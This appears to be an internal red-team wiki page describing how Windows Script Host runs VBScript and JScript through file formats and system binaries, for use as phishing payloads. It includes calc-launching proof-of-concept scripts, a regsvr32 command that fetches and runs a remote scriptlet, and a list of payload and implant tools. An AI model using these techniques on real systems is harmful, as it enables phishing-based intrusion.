# Windows Script Host: VBScript & JScript

- [Overview](#WindowsScriptHost:VBScript&JScript-Overview)
- [Language Support](#WindowsScriptHost:VBScript&JScript-LanguageSupport)
- [Invoking WSH Directly](#WindowsScriptHost:VBScript&JScript-InvokingWSHDirectly)
- [Invoking WSH Via Associated File Formats](#WindowsScriptHost:VBScript&JScript-InvokingWSHViaAssociatedFileFormats)
  - [Visual Basic Script (\*.VBS) & Visual Basic Encoded (\*.VBE)](#WindowsScriptHost:VBScript&JScript-VisualBasicScript(*.VBS)&VisualBasicEncoded(*.VBE))
    - [References:](#WindowsScriptHost:VBScript&JScript-References:)
  - [JScript (\*.JS) & JScript Encoded (\*.JSE)](#WindowsScriptHost:VBScript&JScript-JScript(*.JS)&JScriptEncoded(*.JSE))
  - [Windows Script File (\*.WSF)](#WindowsScriptHost:VBScript&JScript-WindowsScriptFile(*.WSF))
    - [References:](#WindowsScriptHost:VBScript&JScript-References:.1)
- [Invoking WSH Engines In Other Applications](#WindowsScriptHost:VBScript&JScript-InvokingWSHEnginesInOtherApplications)
  - [Visual Basic for Applications (VBA)](#WindowsScriptHost:VBScript&JScript-VisualBasicforApplications(VBA))
  - [Compiled HTML Help (\*.CHM)](#WindowsScriptHost:VBScript&JScript-CompiledHTMLHelp(*.CHM))
  - [HTML Applications (\*.HTA)](#WindowsScriptHost:VBScript&JScript-HTMLApplications(*.HTA))
  - [COM Scriptlets (\*.SCT)](#WindowsScriptHost:VBScript&JScript-COMScriptlets(*.SCT))
  - [Extensible Stylesheet Language (\*.XSL)](#WindowsScriptHost:VBScript&JScript-ExtensibleStylesheetLanguage(*.XSL))
- [Payload Creation](#WindowsScriptHost:VBScript&JScript-PayloadCreation)
  - [Public Tools](#WindowsScriptHost:VBScript&JScript-PublicTools)
  - [Internal Tools](#WindowsScriptHost:VBScript&JScript-InternalTools)

# Overview

Windows Script Host (WSH) is the engine that executes scripting languages on Windows systems. WSH is used to execute scripting languages either directly via script files (e.g. VBScript VBS files) or inside a WSH scripting engine such as Office or HTML Applications (HTAs). WSH is useful as a phishing payload against Windows targets as it provides a way to execute arbitrary code via built-in Windows components.

# Language Support

Built in language support includes:

- VBScript - A Visual Basic 6.0 derived scripting language.
- Visual Basic for Applications (VBA) - A Visual Basic 6.0 derived scripting language similar to VBScript used by [Office macros](/display/STA/Office+Macros).
- JScript - A JavaScript derived scripting language.

Support for [other languages](https://en.wikipedia.org/wiki/Windows_Script_Host#Available_scripting_engines) requires third party components to be installed that are not commonly present on most target systems.

VBScript, VBA and JScript are all subject to [AMSI](/display/STA/AMSI). AMSI support is not currently present for any third-party scripting languages.

# Invoking WSH Directly

WSH can be invoked directly by running [wscript.exe](https://docs.microsoft.com/en-us/windows-server/administration/windows-commands/wscript) or [cscript.exe](https://docs.microsoft.com/en-us/windows-server/administration/windows-commands/cscript) with a script file as an argument.

# Invoking WSH Via Associated File Formats

WSH can be invoked indirectly via associated file formats as shown in examples below.

## Visual Basic Script (\*.VBS) & Visual Basic Encoded (\*.VBE)

```
Dim WshShell, oExec
Set WshShell = CreateObject("WScript.Shell")

Set oExec = WshShell.Exec("calc")
```

### References:

- <https://gallery.technet.microsoft.com/Encode-and-Decode-a-VB-a480d74c>

## JScript (\*.JS) & JScript Encoded (\*.JSE)

```
WshShell = new ActiveXObject("WScript.Shell")
WshShell.run("calc.exe",0,False)
```

## Windows Script File (\*.WSF)

WSF files are essentially a container for executing VBScript and Jscript. Note that WSF files have been heavily used by malware campaigns are likely to be dropped at the border if sent as a raw \*.WSF.

A simple example that launches calc.exe is provided below:

```
<job id="totallylegitimatejob">
<script language="VBScript">
Set objShell = CreateObject("WScript.Shell")
objShell.run("calc.exe"),0,false
</script>
</job>
```

### References:

- <https://msdn.microsoft.com/library/15x4407c(v=VS.84).aspx>

# Invoking WSH Engines In Other Applications

Various Windows components and applications allow WSH to be invoked indirectly via an embedded scripting engine.

## Visual Basic for Applications (VBA)

See [Office Macros](/display/STA/Office+Macros).

## Compiled HTML Help (\*.CHM)

See [Compiled HTML Help (CHM)](/pages/viewpage.action?pageId=44597315) payloads.

## HTML Applications (\*.HTA)

HTML applications can be invoked via opening \*.HTA files or directly via mshta.exe and rundll32.exe.

See [HTML Application (HTA) payloads](/pages/viewpage.action?pageId=43614868).

## COM Scriptlets (\*.SCT)

COM scriptlets are XML files that can contain WSH scripts such as JScript and VBScript. Scriptlets can be invoked by executing Windows components such as regsvr32.

```
<?XML version="1.0"?>
<scriptlet>

<registration
    description="Bandit"
    progid="Bandit"
    version="1.00"
    classid="{AAAA1111-0000-0000-0000-0000FEEDACDC}"
        >
        
        <!-- regsvr32 /s /n /u /i:http://example.com/file.sct scrobj.dll
        <!-- DFIR -->
        <!--            .sct files are downloaded and executed from a path like this -->
        <!-- Though, the name and extension are arbitary.. -->
        <!-- c:\users\USER\appdata\local\microsoft\windows\temporary internet files\content.ie5\2vcqsj3k\file[2].sct -->
        <!-- Based on current research, no registry keys are written, since call "uninstall" -->
        
        
        <!-- Proof Of Concept - Casey Smith @subTee -->
        <script language="JScript">
                <![CDATA[
        
                        var r = new ActiveXObject("WScript.Shell").Run("calc.exe");
        
                ]]>
        </script>
</registration>

<public>
    <method name="Exec"></method>
</public>
<script language="JScript">
<![CDATA[
        
        function Exec()
        {
                var r = new ActiveXObject("WScript.Shell").Run("cmd.exe");
        }
        
]]>
</script>

</scriptlet>
```

## Extensible Stylesheet Language (\*.XSL)

Some Windows applications can invoke XSL scripts which can contain VBScript and JScript. An example of this is *wmic.exe* as used in [SquiblyTwo](http://subt0x11.blogspot.com/2018/04/wmicexe-whitelisting-bypass-hacking.html) by Subtee.

# Payload Creation

## Public Tools

- [GadgetToJScript](https://github.com/med0x2e/GadgetToJScript) is an implementation of the DotNetToJScript technique via registration free COM objects
- [genxlm](https://github.com/med0x2e/genxlm) can create JScript payloads that execute shellcode inside Excel via Excel 4.0 macros
- [SharpShooter](https://github.com/mdsecactivebreach/SharpShooter) ([AMSI unsafe](/display/STA/AMSI))
- [CACTUSTORCH](https://github.com/mdsecactivebreach/CACTUSTORCH) ([AMSI unsafe](/display/STA/AMSI))
- [StarFighters](https://github.com/Cn33liz/StarFighters) ([AMSI unsafe](/display/STA/AMSI))
- [DotNetToJScript](https://github.com/tyranid/DotNetToJScript) ([AMSI unsafe](/display/STA/AMSI))

## Internal Tools

- EXILED FANTAIL can create JScript and VBScript payloads that execute shellcode inside Excel via an Excel COM object and Excel 4.0 macros.
- EXPOSED TOUCAN can create JScript and VBScript payloads that perform authentication using Windows credentials to external HTTP URLs regardless of security settings
- PIRATE RADIO is a JScript implant
- GUERRILLA RADIO is a payload delivery framework that includes JScript payloads.